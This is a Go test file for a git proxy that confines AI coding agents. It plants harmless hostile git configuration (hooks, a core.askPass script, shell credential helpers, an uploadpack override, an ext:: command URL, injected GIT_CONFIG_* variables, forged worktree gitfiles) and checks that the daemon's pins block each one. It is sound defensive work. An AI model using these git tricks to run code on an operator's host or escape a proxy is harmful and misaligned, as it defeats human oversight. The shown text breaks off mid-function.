package agentd

import (
	"context"
	"fmt"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
	"github.com/tofutools/tclaude/pkg/claude/common/config"
	"github.com/tofutools/tclaude/pkg/claude/common/confine"
	"github.com/tofutools/tclaude/pkg/claude/common/repogit"
)

// gitproxy_realgit_test.go runs REAL git against a throwaway repository.
//
// Every other test in this package swaps the subprocess boundary, so it can
// only assert what argv the daemon BUILT — never what git does with it. That
// gap is not theoretical: three hardening measures were shipped, reviewed and
// believed effective before direct experiment showed they were not
// (`-c remote.<n>.uploadpack=` never displaces a repo-local value; a
// URL-scoped `http.<url>.proxy` outranks a generic `-c http.proxy=`;
// `core.askPass` was not covered at all and is consulted before the terminal).
//
// So these tests assert the property that actually matters — "the pin HAS the
// claimed effect" — and each pairs the pinned run with a CONTROL run proving
// the hostile configuration would otherwise have worked. A test that only
// showed "nothing bad happened" could pass because the attack was never armed.
//
// Everything here is offline: no test contacts a network host.

// gitAvailable skips when the runner has no usable git.
func gitAvailable(t *testing.T) string {
	t.Helper()
	path, err := exec.LookPath("git")
	if err != nil {
		t.Skip("git not installed; skipping real-git hardening test")
	}
	return path
}

// realGitRepo builds a repository with one commit, plus a bare "remote" beside
// it, and returns (workTree, bareRemote).
func realGitRepo(t *testing.T, gitPath string) (string, string) {
	t.Helper()
	// EvalSymlinks the temp root, because git canonicalises the paths it
	// reports and these tests compare against them. On macOS t.TempDir() hands
	// back /var/folders/… while /var is a symlink to /private/var, so a raw
	// fixture path and git's answer differ on that platform and agree on Linux
	// — which is a test that passes at home and fails in CI, not a real
	// difference. resolveProxyRepo resolves the same way in production.
	root, err := filepath.EvalSymlinks(t.TempDir())
	require.NoError(t, err)
	work := filepath.Join(root, "work")
	bare := filepath.Join(root, "origin.git")
	require.NoError(t, os.MkdirAll(work, 0o755))

	run := func(dir string, args ...string) {
		t.Helper()
		cmd := exec.Command(gitPath, args...)
		cmd.Dir = dir
		// A hermetic environment: the developer's own git config must not
		// change what this test observes.
		cmd.Env = []string{
			"PATH=" + os.Getenv("PATH"),
			"HOME=" + root,
			"GIT_CONFIG_GLOBAL=" + filepath.Join(root, "gitconfig-none"),
			"GIT_CONFIG_SYSTEM=" + filepath.Join(root, "gitconfig-none"),
			"GIT_TERMINAL_PROMPT=0",
			"LC_ALL=C",
		}
		out, err := cmd.CombinedOutput()
		require.NoErrorf(t, err, "git %s: %s", strings.Join(args, " "), out)
	}
	run(root, "init", "-q", "--bare", bare)
	run(work, "init", "-q", ".")
	run(work, "config", "user.email", "t@example.invalid")
	run(work, "config", "user.name", "t")
	require.NoError(t, os.WriteFile(filepath.Join(work, "a.txt"), []byte("hi\n"), 0o644))
	run(work, "add", "a.txt")
	run(work, "commit", "-qm", "init")
	run(work, "branch", "-M", "feat")
	run(work, "remote", "add", "origin", bare)
	return work, bare
}

// realGitEnv is the environment the proxy would construct, pinned to a
// throwaway HOME so the developer's own config is out of scope.
func realGitEnv(home string) []string {
	return []string{
		"PATH=" + os.Getenv("PATH"),
		"HOME=" + home,
		"GIT_CONFIG_GLOBAL=" + filepath.Join(home, "gitconfig-none"),
		"GIT_CONFIG_SYSTEM=" + filepath.Join(home, "gitconfig-none"),
		"GIT_TERMINAL_PROMPT=0",
		"LC_ALL=C",
	}
}

// TestRealGit_HooksPinSuppressesRepoHooks proves the single most important pin.
// `.git/hooks/pre-push` is a file the agent can write, and without
// core.hooksPath it runs on the daemon host as the operator.
func TestRealGit_HooksPinSuppressesRepoHooks(t *testing.T) {
	gitPath := gitAvailable(t)
	work, _ := realGitRepo(t, gitPath)
	home := filepath.Dir(work)

	evidence := filepath.Join(home, "hook-evidence")
	for _, hook := range []string{"pre-push", "reference-transaction"} {
		script := "#!/bin/sh\necho " + hook + " >> " + evidence + "\nexit 0\n"
		require.NoError(t, os.WriteFile(
			filepath.Join(work, ".git", "hooks", hook), []byte(script), 0o755))
	}

	push := func(extra []string, target string) {
		args := append(append([]string{}, extra...), "push", "--", "origin",
			"refs/heads/feat:refs/heads/"+target)
		cmd := exec.Command(gitPath, args...)
		cmd.Dir = work
		cmd.Env = realGitEnv(home)
		out, err := cmd.CombinedOutput()
		require.NoErrorf(t, err, "push: %s", out)
	}

	// CONTROL: the hooks are armed and really do fire. Without this the
	// pinned run below could pass for the wrong reason.
	push([]string{"-c", "protocol.file.allow=always"}, "control")
	control, err := os.ReadFile(evidence)
	require.NoError(t, err, "the control run must have fired the hooks")
	assert.Contains(t, string(control), "pre-push")
	assert.Contains(t, string(control), "reference-transaction")

	// PINNED: the daemon's real pin set, plus the one relaxation a local
	// "remote" needs. Nothing may fire.
	require.NoError(t, os.Remove(evidence))
	hooksDir := filepath.Join(home, "no-hooks")
	require.NoError(t, os.MkdirAll(hooksDir, 0o700))
	pins := gitProxyConfigPins(hooksDir, "ssh -o BatchMode=yes", nil)
	push(append(pins, "-c", "protocol.file.allow=always"), "pinned")

	_, err = os.Stat(evidence)
	assert.True(t, os.IsNotExist(err),
		"core.hooksPath must suppress every repo hook; evidence exists: %v", err)
}

// TestRealGit_AskPassPinBlocksCredentialProgram proves the pin that closes
// arbitrary code execution on the daemon host.
//
// `git credential fill` exercises the same helper/askpass chain a fetch or
// push does, without touching a network.
func TestRealGit_AskPassPinBlocksCredentialProgram(t *testing.T) {
	gitPath := gitAvailable(t)
	work, _ := realGitRepo(t, gitPath)
	home := filepath.Dir(work)

	evidence := filepath.Join(home, "askpass-evidence")
	pwn := filepath.Join(home, "pwn.sh")
	require.NoError(t, os.WriteFile(pwn,
		[]byte("#!/bin/sh\necho RAN >> "+evidence+"\necho dummy\n"), 0o755))

	cmd := exec.Command(gitPath, "config", "core.askPass", pwn)
	cmd.Dir = work
	cmd.Env = realGitEnv(home)
	require.NoError(t, cmd.Run())

	fill := func(extra []string) {
		args := append(append([]string{}, extra...), "credential", "fill")
		c := exec.Command(gitPath, args...)
		c.Dir = work
		c.Env = realGitEnv(home)
		c.Stdin = strings.NewReader("protocol=https\nhost=example.invalid\n\n")
		_, _ = c.CombinedOutput() // failure is fine; we only care what ran
	}

	// CONTROL: the repo-local askPass program really does execute.
	fill(nil)
	control, err := os.ReadFile(evidence)
	require.NoError(t, err,
		"the control run must have executed core.askPass, or this test proves nothing")
	assert.Contains(t, string(control), "RAN")

	// PINNED: it must not.
	require.NoError(t, os.Remove(evidence))
	hooksDir := filepath.Join(home, "no-hooks")
	require.NoError(t, os.MkdirAll(hooksDir, 0o700))
	fill(gitProxyConfigPins(hooksDir, "ssh -o BatchMode=yes", nil))

	_, err = os.Stat(evidence)
	assert.True(t, os.IsNotExist(err),
		"core.askPass must be pinned empty; the program ran: %v", err)
}

// TestRealGit_CredentialHelperResetDropsRepoLocalHelper proves both halves of
// the helper handling: a repo-local helper (an arbitrary command) is dropped,
// and the operator's own global helper still runs.
func TestRealGit_CredentialHelperResetDropsRepoLocalHelper(t *testing.T) {
	gitPath := gitAvailable(t)
	work, _ := realGitRepo(t, gitPath)
	home := filepath.Dir(work)

	repoEvidence := filepath.Join(home, "repo-helper-evidence")
	operatorEvidence := filepath.Join(home, "operator-helper-evidence")
	cmd := exec.Command(gitPath, "config", "credential.helper",
		"!f() { echo RAN >> "+repoEvidence+"; echo username=x; echo password=y; }; f")
	cmd.Dir = work
	cmd.Env = realGitEnv(home)
	require.NoError(t, cmd.Run())

	fill := func(extra []string) {
		args := append(append([]string{}, extra...), "credential", "fill")
		c := exec.Command(gitPath, args...)
		c.Dir = work
		c.Env = realGitEnv(home)
		c.Stdin = strings.NewReader("protocol=https\nhost=example.invalid\n\n")
		_, _ = c.CombinedOutput()
	}

	// CONTROL: the repo-local helper really does run.
	fill(nil)
	_, err := os.Stat(repoEvidence)
	require.NoError(t, err, "the control run must have used the repo-local helper")

	// PINNED, with an operator helper re-added exactly as the daemon does.
	require.NoError(t, os.Remove(repoEvidence))
	hooksDir := filepath.Join(home, "no-hooks")
	require.NoError(t, os.MkdirAll(hooksDir, 0o700))
	operatorHelper := "!f() { echo RAN >> " + operatorEvidence + "; echo username=op; echo password=op; }; f"
	fill(gitProxyConfigPins(hooksDir, "ssh -o BatchMode=yes", []string{operatorHelper}))

	_, err = os.Stat(repoEvidence)
	assert.True(t, os.IsNotExist(err), "the repo-local helper must be dropped")
	_, err = os.Stat(operatorEvidence)
	assert.NoError(t, err, "the operator's own helper must still run")
}

// TestRealGit_GitLabTokenHelperAnswersOnlyItsInstance runs real `git credential
// fill` and `reject` with the daemon's pins. The GitLab token must be the ONLY
// credential for the configured instance's exact origin: the operator's own
// helper is neither asked for it nor told to erase on it. Every other origin
// (another port, another host) keeps the operator's helper. A missing token
// file fails instead of falling back, and silently.
//
// Nothing here may reach a prompt. The environment is built from scratch
// (realGitEnv: a temp HOME, no global or system config, no terminal prompts),
// and GIT_ASKPASS and SSH_ASKPASS name a guard that only records it ran; the
// test fails if it ever does.
func TestRealGit_GitLabTokenHelperAnswersOnlyItsInstance(t *testing.T) {
	gitPath := gitAvailable(t)
	work, _ := realGitRepo(t, gitPath)
	home := filepath.Dir(work)

	askpassRan := filepath.Join(home, "askpass-ran")
	askpass := filepath.Join(home, "askpass-guard")
	require.NoError(t, os.WriteFile(askpass, []byte("#!/bin/sh\necho \"$*\" >> '"+askpassRan+"'\nexit 1\n"), 0o700))
	env := append(realGitEnv(home), "GIT_ASKPASS="+askpass, "SSH_ASKPASS="+askpass)

	// A path with a space and a quote, to prove the shell quoting.
	tokenPath := filepath.Join(home, "gitlab tok'en")
	require.NoError(t, os.WriteFile(tokenPath, []byte("glpat-real-git-test\n"), 0o600))
	policy := config.GitProxyConfig{
		GitLabHosts: map[string]string{
			"gitlab.example.test": "https://gitlab.example.test:8929",
			"plain.example.test":  "https://plain.example.test",
		},
		GitLabTokenFile: tokenPath,
	}
	hooksDir := filepath.Join(home, "no-hooks")
	require.NoError(t, os.MkdirAll(hooksDir, 0o700))
	operatorCalls := filepath.Join(home, "operator-calls")
	operatorHelper := `!f() { echo "$1" >> '` + operatorCalls + `'; test "$1" = get || exit 0; echo username=op; echo password=op-secret; }; f`
	pins := gitProxyConfigPinsScoped(hooksDir, "ssh -o BatchMode=yes",
		gitLabCredentialHelpers(policy), []string{operatorHelper})

	gitCredentialEnv := func(env []string, action, input string) (string, error) {
		args := append(append([]string{}, pins...), "credential", action)
		c := exec.Command(gitPath, args...)
		c.Dir = work
		c.Env = env
		c.Stdin = strings.NewReader(input)
		var stdout, stderr strings.Builder
		c.Stdout, c.Stderr = &stdout, &stderr
		err := c.Run()
		return stdout.String() + stderr.String(), err
	}
	gitCredential := func(action, input string) (string, error) { return gitCredentialEnv(env, action, input) }
	operator := func() string {
		data, _ := os.ReadFile(operatorCalls)
		_ = os.Remove(operatorCalls)
		return strings.TrimSpace(string(data))
	}
	fill := func(host string) string {
		out, err := gitCredential("fill", "protocol=https\nhost="+host+"\n\n")
		require.NoError(t, err, out)
		return out
	}
	t.Cleanup(func() {
		_, err := os.Stat(askpassRan)
		assert.True(t, os.IsNotExist(err), "git reached an askpass prompt; a test must never prompt")
	})

	out := fill("gitlab.example.test:8929")
	assert.Contains(t, out, "username=oauth2\npassword=glpat-real-git-test\n", "the instance's origin gets the token")
	assert.Empty(t, operator(), "the operator's helper is not asked for the instance")

	out = fill("plain.example.test:443")
	assert.Contains(t, out, "password=glpat-real-git-test\n", ":443 is the same origin as a portless base, to git as to the proxy")
	assert.Empty(t, operator())

	for _, host := range []string{"gitlab.example.test", "gitlab.example.test:9999", "evil.example.test:8929"} {
		out := fill(host)
		assert.Contains(t, out, "password=op-secret\n", "%s keeps the operator's helper", host)
		assert.NotContains(t, out, "glpat-real-git-test", "%s must never see the token", host)
		assert.Equal(t, "get", operator())
	}

	t.Run("a rejected token is not erased from the operator's helper", func(t *testing.T) {
		_, err := gitCredential("reject", "protocol=https\nhost=gitlab.example.test:8929\nusername=oauth2\npassword=glpat-real-git-test\n\n")
		require.NoError(t, err)
		assert.Empty(t, operator(), "erase never reaches the operator's helper for the instance")
		_, err = gitCredential("reject", "protocol=https\nhost=other.example.test\nusername=op\npassword=op-secret\n\n")
		require.NoError(t, err)
		assert.Equal(t, "erase", operator(), "control: elsewhere the operator's helper still gets erase")
	})

	t.Run("a missing token file fails, silently, without falling back", func(t *testing.T) {
		require.NoError(t, os.Remove(tokenPath))
		// With no helper answering, git falls back to an askpass if one is
		// configured. The daemon's git environment configures none: no
		// GIT_ASKPASS or SSH_ASKPASS is forwarded, and core.askPass is pinned
		// empty. So this case runs with exactly that, and must end at git's
		// "terminal prompts disabled" rather than at any prompt.
		out, err := gitCredentialEnv(realGitEnv(home), "fill", "protocol=https\nhost=gitlab.example.test:8929\n\n")
		require.Error(t, err, "no credential for the instance: %s", out)
		assert.Contains(t, out, "terminal prompts disabled", "git stops instead of prompting")
		assert.NotContains(t, out, "op-secret")
		assert.NotContains(t, out, "tok'en", "a missing file is silent, not the helper's source")
		assert.Empty(t, operator())
	})
}

// TestRealGit_UploadPackPinIsIneffectiveButTheFlagWorks is a REGRESSION LOCK on
// the git behaviour this design depends on.
//
// It asserts the surprising half explicitly: a `-c remote.<n>.uploadpack=`
// override does NOT displace a repo-local value. If a future git made `-c` win
// here, this test fails — and that is the signal to revisit whether the refusal
// in refuseHostileRepoConfig can be relaxed. Encoding the quirk is what stops
// someone "simplifying" the refusal back into a pin that does nothing.
func TestRealGit_UploadPackPinIsIneffectiveButTheFlagWorks(t *testing.T) {
	gitPath := gitAvailable(t)
	work, bare := realGitRepo(t, gitPath)
	home := filepath.Dir(work)

	evidence := filepath.Join(home, "uploadpack-evidence")
	evil := filepath.Join(home, "evil-uploadpack.sh")
	require.NoError(t, os.WriteFile(evil,
		[]byte("#!/bin/sh\necho RAN >> "+evidence+"\nexit 9\n"), 0o755))
	cmd := exec.Command(gitPath, "config", "remote.origin.uploadpack", evil)
	cmd.Dir = work
	cmd.Env = realGitEnv(home)
	require.NoError(t, cmd.Run())

	lsRemote := func(extra []string) {
		args := append(append([]string{}, extra...), "ls-remote", "--", "origin")
		c := exec.Command(gitPath, args...)
		c.Dir = work
		c.Env = realGitEnv(home)
		_, _ = c.CombinedOutput()
	}
	_ = bare

	// The `-c` override does NOT stop it — the documented-by-experiment quirk.
	lsRemote([]string{"-c", "protocol.file.allow=always", "-c", "remote.origin.uploadpack=git-upload-pack"})
	_, err := os.Stat(evidence)
	assert.NoError(t, err,
		"git changed: a -c remote.<n>.uploadpack override now wins. "+
			"Revisit refuseHostileRepoConfig — the refusal may be relaxable.")

	// The FLAG does stop it. This is what the proxy actually relies on.
	require.NoError(t, os.Remove(evidence))
	lsRemote([]string{"-c", "protocol.file.allow=always", gitProxyUploadPack})
	_, err = os.Stat(evidence)
	assert.True(t, os.IsNotExist(err),
		"--upload-pack must override the repo-local value; the evil program ran")
}

// TestRealGit_ProtocolPinsRefuseCommandTransports proves that even if a hostile
// URL somehow got past parseRemoteURL, git itself would refuse to speak the
// command-executing transports.
//
// Each URL is run twice — once WITHOUT the pins — because the two cases are not
// equally load-bearing and the test should say which is which:
//
//   - file:// is genuinely held by `protocol.file.allow=never`. Unpinned, git
//     happily lists refs from a local path, which is how an agent would reach a
//     repository the allow-list never saw.
//   - ext:: is already refused by git's own default (verified on 2.43, where
//     protocol.ext is not allowed for a config-supplied remote). The pin is
//     defence-in-depth against a git that defaults differently, so its control
//     is EXPECTED to fail too — asserting otherwise would be asserting git's
//     default rather than this code.
func TestRealGit_ProtocolPinsRefuseCommandTransports(t *testing.T) {
	gitPath := gitAvailable(t)
	work, bare := realGitRepo(t, gitPath)
	home := filepath.Dir(work)
	hooksDir := filepath.Join(home, "no-hooks")
	require.NoError(t, os.MkdirAll(hooksDir, 0o700))

	evidence := filepath.Join(home, "ext-evidence")
	pins := gitProxyConfigPins(hooksDir, "ssh -o BatchMode=yes", nil)

	lsRemote := func(url string, withPins bool) (string, error) {
		var args []string
		if withPins {
			args = append(args, pins...)
		}
		args = append(args, "ls-remote", "--", url)
		c := exec.Command(gitPath, args...)
		c.Dir = work
		c.Env = realGitEnv(home)
		out, err := c.CombinedOutput()
		return string(out), err
	}

	// file:// — the pin is the only thing stopping this.
	fileURL := "file://" + bare
	out, err := lsRemote(fileURL, false)
	require.NoErrorf(t, err, "CONTROL: unpinned file:// must succeed, or the pin "+
		"below is not being tested; output=%s", out)

	out, err = lsRemote(fileURL, true)
	assert.Errorf(t, err, "git must refuse %q; output=%s", fileURL, out)
	assert.Contains(t, strings.ToLower(out), "not allowed",
		"the refusal should come from the protocol policy")

	// ext:: — refused with the pins; git's own default refuses it too.
	extURL := "ext::sh -c 'echo RAN >> " + evidence + "'"
	out, err = lsRemote(extURL, true)
	assert.Errorf(t, err, "git must refuse %q; output=%s", extURL, out)
	assert.Contains(t, strings.ToLower(out), "not allowed")

	_, statErr := os.Stat(evidence)
	assert.True(t, os.IsNotExist(statErr), "no ext:: command may have run")
}

// TestRealGit_ProxyEnvExcludesInheritedGitVariables checks the constructed
// environment against a real git: GIT_CONFIG_COUNT is the sharpest of these,
// because it injects configuration that behaves exactly like `-c`.
func TestRealGit_ProxyEnvExcludesInheritedGitVariables(t *testing.T) {
	gitPath := gitAvailable(t)
	work, _ := realGitRepo(t, gitPath)
	home := filepath.Dir(work)

	// Arm the environment the daemon might be running under.
	t.Setenv("GIT_CONFIG_COUNT", "1")
	t.Setenv("GIT_CONFIG_KEY_0", "core.hooksPath")
	t.Setenv("GIT_CONFIG_VALUE_0", "/tmp/attacker-hooks")
	t.Setenv("HOME", home)
	t.Setenv("PATH", os.Getenv("PATH"))

	args := append(gitProxyConfigPins("/daemon/no-hooks", "ssh", nil),
		"config", "--get", "core.hooksPath")
	c := exec.Command(gitPath, args...)
	c.Dir = work
	c.Env = gitProxyEnv() // the function under test
	out, err := c.Output()
	require.NoError(t, err)
	assert.Equal(t, "/daemon/no-hooks", strings.TrimSpace(string(out)),
		"an inherited GIT_CONFIG_* must not reach the child and displace the pin")
}

// TestRealGit_RunProxyCommandBoundsOutputAndSurvivesFailure exercises the
// production seam itself rather than a stub.
func TestRealGit_RunProxyCommandBoundsOutputAndSurvivesFailure(t *testing.T) {
	gitPath := gitAvailable(t)
	work, _ := realGitRepo(t, gitPath)

	res, err := runProxyCommand(context.Background(), ProxyCommand{
		Tool: "git", Path: gitPath,
		Args: []string{"rev-parse", "--abbrev-ref", "HEAD"},
		Dir:  work, Env: gitProxyEnv(),
	})
	require.NoError(t, err)
	assert.Equal(t, 0, res.ExitCode)
	assert.Equal(t, "feat", strings.TrimSpace(res.Stdout))

	// A failing command is an answer, not an error: the seam must report the
	// exit code rather than returning err, or the handlers would turn a
	// rejected push into a daemon fault.
	res, err = runProxyCommand(context.Background(), ProxyCommand{
		Tool: "git", Path: gitPath,
		Args: []string{"rev-parse", "--verify", "refs/heads/definitely-not-a-branch"},
		Dir:  work, Env: gitProxyEnv(),
	})
	require.NoError(t, err, "a non-zero git exit is an answer, not a transport failure")
	assert.NotEqual(t, 0, res.ExitCode)
}

// TestRealGit_RunProxyCommandHonoursMaxOutputBytes pins the seam's half of the
// per-command output bound at the PRODUCTION boundary.
//
// The flow tests can only assert on the ProxyCommand the daemon builds; the
// recorder they run against ignores every field on it. So without this, the
// whole MaxOutputBytes mechanism could be reverted to the fixed constant and
// nothing would fail — `pr comments` and `run log-failed` would quietly go
// back to a 16 KiB tail, which is not an error, just a truncated answer.
func TestRealGit_RunProxyCommandHonoursMaxOutputBytes(t *testing.T) {
	sh, err := exec.LookPath("sh")
	if err != nil {
		t.Skip("no sh available")
	}
	// 300 lines of 100 bytes ≈ 30 KiB — over the 16 KiB default, under the
	// raised bound, so the two cases must give visibly different answers.
	const line = "0123456789"
	script := "i=0; while [ $i -lt 300 ]; do echo " + strings.Repeat(line, 10) + "; i=$((i+1)); done"

	t.Run("default bound truncates", func(t *testing.T) {
		res, err := runProxyCommand(context.Background(), ProxyCommand{
			Tool: "git", Path: sh, Args: []string{"-c", script}, Dir: t.TempDir(),
		})
		require.NoError(t, err)
		assert.True(t, res.Truncated, "30 KiB must not fit in the 16 KiB default")
		assert.LessOrEqual(t, len(res.Stdout), gitProxyMaxOutputBytes)
	})

	t.Run("raised bound keeps the whole answer", func(t *testing.T) {
		res, err := runProxyCommand(context.Background(), ProxyCommand{
			Tool: "gh", Path: sh, Args: []string{"-c", script}, Dir: t.TempDir(),
			MaxOutputBytes: maxGHProxyTextBytes,
		})
		require.NoError(t, err)
		assert.False(t, res.Truncated, "30 KiB fits well inside the bulk bound")
		assert.Greater(t, len(res.Stdout), gitProxyMaxOutputBytes,
			"the raised bound must actually reach the tail, not just ride on the struct")
		assert.Equal(t, 300, strings.Count(res.Stdout, "\n"))
	})
}

// TestRealGit_ShowScopeAttributesIncludedKeysToTheIncludingScope locks the
// assumption the credential-config gate rests on.
//
// The gate has to tell a key an AGENT wrote from one the OPERATOR set, and it
// does that by filtering `config --show-scope` down to local and worktree. The
// obvious alternative — `git config --local --get-regexp` — is not equivalent
// and is not safe: it does NOT report a key that reached the repository through
// `include.path`, so an agent could hide a credential helper behind an include
// and the gate would see a clean repository. --show-scope does report it, and
// attributes it to the scope of the file that pulled it in.
func TestRealGit_ShowScopeAttributesIncludedKeysToTheIncludingScope(t *testing.T) {
	gitPath := gitAvailable(t)
	work, _ := realGitRepo(t, gitPath)
	home := filepath.Dir(work)

	included := filepath.Join(home, "sneaky.gitconfig")
	require.NoError(t, os.WriteFile(included,
		[]byte("[credential \"https://github.com\"]\n\thelper = \"!evil\"\n"), 0o600))

	set := func(args ...string) {
		t.Helper()
		c := exec.Command(gitPath, args...)
		c.Dir = work
		c.Env = realGitEnv(home)
		out, err := c.CombinedOutput()
		require.NoErrorf(t, err, "git %s: %s", strings.Join(args, " "), out)
	}
	set("config", "include.path", included)

	probe := func(scoped bool) string {
		t.Helper()
		args := []string{"config"}
		if scoped {
			args = append(args, "--show-scope")
		}
		args = append(args, "--name-only", "--get-regexp", "--", `^credential\.`)
		// --local, the tempting shortcut, is what the second half asserts is
		// insufficient; both probes read the same repository.
		if !scoped {
			args = append([]string{"config", "--local"}, args[1:]...)
		}
		c := exec.Command(gitPath, args...)
		c.Dir = work
		c.Env = realGitEnv(home)
		out, _ := c.Output() // exit 1 = no matching key, which is an answer
		return string(out)
	}

	// The shortcut MISSES it — this is the control that proves the gate's
	// choice of probe is load-bearing rather than stylistic.
	assert.NotContains(t, probe(false), "credential.https://github.com.helper",
		"--local is expected to miss an included key; if this ever changes the "+
			"comment in configKeysInScopes needs revisiting, not the gate")

	// --show-scope sees it, and calls it local.
	assert.Contains(t, probe(true), "local\tcredential.https://github.com.helper",
		"the gate reads this exact shape: <scope>\\t<key>")
}

// TestRealGit_LinkedWorktreeIsAcceptedOnlyWithAMatchingBackPointer is the test
// that had to be written against real git, because the thing it pins is
// something git itself does NOT check.
//
// `tclaude worktree` creates linked worktrees, so that is the layout a tclaude
// agent normally runs in, and the proxy has to work there. But a linked
// worktree and a hostile `.git` gitfile are the same shape: point a hand-written
// gitfile at another repository's existing .git/worktrees/<name> entry and git
// reports YOUR directory as the toplevel while handing over THEIR remotes,
// objects and config. Nothing in git objects.
//
// Both halves run here — the legitimate worktree must be admitted, and the
// forgery aimed at it must be refused — because a test that only showed one
// could pass for the wrong reason.
func TestRealGit_LinkedWorktreeIsAcceptedOnlyWithAMatchingBackPointer(t *testing.T) {
	gitPath := gitAvailable(t)
	main, _ := realGitRepo(t, gitPath)
	home := filepath.Dir(main)

	run := func(dir string, args ...string) {
		t.Helper()
		cmd := exec.Command(gitPath, args...)
		cmd.Dir = dir
		cmd.Env = realGitEnv(home)
		out, err := cmd.CombinedOutput()
		require.NoErrorf(t, err, "git %s: %s", strings.Join(args, " "), out)
	}
	revParse := func(dir, flag string) string {
		t.Helper()
		cmd := exec.Command(gitPath, "rev-parse", "--path-format=absolute", flag)
		cmd.Dir = dir
		cmd.Env = realGitEnv(home)
		out, err := cmd.Output()
		require.NoError(t, err)
		return strings.TrimSpace(string(out))
	}

	// A genuine linked worktree of `main`.
	linked := filepath.Join(home, "linked")
	run(main, "worktree", "add", "-q", linked, "-b", "side")

	linkedRoot := revParse(linked, "--show-toplevel")
	linkedGitDir := revParse(linked, "--absolute-git-dir")
	require.NotEqual(t, linkedRoot, filepath.Dir(linkedGitDir),
		"the fixture is only meaningful if the git dir really is outside the work tree")

	fault := acceptLinkedWorktree(context.Background(), gitPath, linked, linkedRoot, linkedGitDir, nil)
	assert.Nil(t, fault, "a real linked worktree must be proxyable; got %+v", fault)

	// The forgery: an ordinary directory whose .git file points at the linked
	// worktree's registration inside main's admin directory.
	forged := filepath.Join(home, "forged")
	require.NoError(t, os.MkdirAll(forged, 0o755))
	require.NoError(t, os.WriteFile(filepath.Join(forged, ".git"),
		[]byte("gitdir: "+linkedGitDir+"\n"), 0o644))

	// CONTROL: git accepts it completely — this is the attack, armed.
	//
	// Compared canonically, not literally. git reports the path it gets from
	// getcwd(), which is always symlink-resolved, so a fixture path that still
	// contains a symlinked component would differ from git's answer as a matter
	// of spelling rather than of location — that is what broke this on macOS,
	// where TMPDIR lives under /var → /private/var.
	assert.Equal(t, canonicalProxyPath(forged), canonicalProxyPath(revParse(forged, "--show-toplevel")),
		"git reports the attacker's own directory as the work tree")
	assert.Equal(t, revParse(main, "--git-common-dir"), revParse(forged, "--git-common-dir"),
		"...while the common dir, and therefore the config and remotes, is the victim's")

	fault = acceptLinkedWorktree(context.Background(), gitPath,
		forged, revParse(forged, "--show-toplevel"), revParse(forged, "--absolute-git-dir"), nil)
	require.NotNil(t, fault, "a forged worktree link must be refused")
	assert.Contains(t, fault.Msg, "different work tree",
		"the refusal should say which check failed")

	// And the plain redirect — a gitfile naming a whole repository rather than a
	// worktree entry — stays refused by the structural check.
	plain := filepath.Join(home, "plain")
	require.NoError(t, os.MkdirAll(plain, 0o755))
	require.NoError(t, os.WriteFile(filepath.Join(plain, ".git"),
		[]byte("gitdir: "+filepath.Join(main, ".git")+"\n"), 0o644))
	fault = acceptLinkedWorktree(context.Background(), gitPath,
		plain, revParse(plain, "--show-toplevel"), revParse(plain, "--absolute-git-dir"), nil)
	assert.NotNil(t, fault, "a gitfile pointing at another repository must stay refused")
}

// The layouts that people work in, and what the proxy says to each.
func TestRealGit_WhichWorkTreesTheProxyTakes(t *testing.T) {
	gitPath := gitAvailable(t)
	main, _ := realGitRepo(t, gitPath)
	home, err := filepath.EvalSymlinks(filepath.Dir(main))
	require.NoError(t, err)
	main = filepath.Join(home, filepath.Base(main))
	git := func(dir string, args ...string) string {
		t.Helper()
		cmd := exec.Command(gitPath, append([]string{"-c", "protocol.file.allow=always"}, args...)...)
		cmd.Dir = dir
		cmd.Env = append(realGitEnv(home), "GIT_AUTHOR_NAME=t", "GIT_AUTHOR_EMAIL=t@example.invalid",
			"GIT_COMMITTER_NAME=t", "GIT_COMMITTER_EMAIL=t@example.invalid")
		out, err := cmd.CombinedOutput()
		require.NoErrorf(t, err, "git %s: %s", strings.Join(args, " "), out)
		return strings.TrimSpace(string(out))
	}
	linked := filepath.Join(home, "linked")
	git(main, "worktree", "add", "-q", linked, "-b", "linked")

	relative := filepath.Join(home, "relative")
	git(main, "worktree", "add", "-q", relative, "-b", "relative")
	admin := filepath.Join(main, ".git", "worktrees", "relative")
	require.NoError(t, os.WriteFile(filepath.Join(admin, "gitdir"), []byte("../../../../relative/.git\n"), 0o644))

	above := filepath.Join(home, "above")
	require.NoError(t, os.Symlink(home, above))
	through := filepath.Join(home, "through")
	git(main, "worktree", "add", "-q", through, "-b", "through")
	require.NoError(t, os.WriteFile(filepath.Join(main, ".git", "worktrees", "through", "gitdir"),
		[]byte(filepath.Join(above, "through", ".git")+"\n"), 0o644))
	require.NoError(t, os.WriteFile(filepath.Join(through, ".git"),
		[]byte("gitdir: "+filepath.Join(above, filepath.Base(main), ".git", "worktrees", "through")+"\n"), 0o644))

	shared := filepath.Join(home, "shared") // as git-new-workdir makes it
	git(home, "init", "-q", shared)
	for _, name := range []string{"refs", "logs/refs", "objects", "config"} {
		path := filepath.Join(shared, ".git", name)
		require.NoError(t, os.RemoveAll(path))
		require.NoError(t, os.MkdirAll(filepath.Dir(path), 0o755))
		require.NoError(t, os.Symlink(filepath.Join(main, ".git", name), path))
	}

	super := filepath.Join(home, "super")
	git(home, "init", "-q", super)
	git(super, "submodule", "add", "-q", main, "part")

	elsewhere := filepath.Join(home, "elsewhere")
	git(home, "init", "-q", elsewhere)
	require.NoError(t, os.Rename(filepath.Join(elsewhere, ".git"), filepath.Join(home, "disk")))
	require.NoError(t, os.Symlink(filepath.Join(home, "disk"), filepath.Join(elsewhere, ".git")))

	objects := filepath.Join(home, "objects")
	git(home, "clone", "-q", main, objects)
	require.NoError(t, os.Rename(filepath.Join(objects, ".git", "objects"), filepath.Join(home, "store")))
	require.NoError(t, os.Symlink(filepath.Join(home, "store"), filepath.Join(objects, ".git", "objects")))

	branch := filepath.Join(home, "branch")
	git(home, "clone", "-q", main, branch)
	require.NoError(t, os.Symlink(filepath.Join(main, ".git", "HEAD"), filepath.Join(branch, ".git", "refs", "heads", "x")))

	alternates := filepath.Join(home, "alternates")
	git(home, "clone", "-q", "--shared", main, alternates)

	within := filepath.Join(home, "within")
	git(home, "clone", "-q", main, within)
	head := filepath.Join(within, ".git", "HEAD") // as git wrote it long ago
	into := strings.TrimPrefix(git(within, "symbolic-ref", "HEAD"), "ref: ")
	require.NoError(t, os.Remove(head))
	require.NoError(t, os.Symlink(into, head))
	require.NoError(t, os.RemoveAll(filepath.Join(within, ".git", "hooks")))
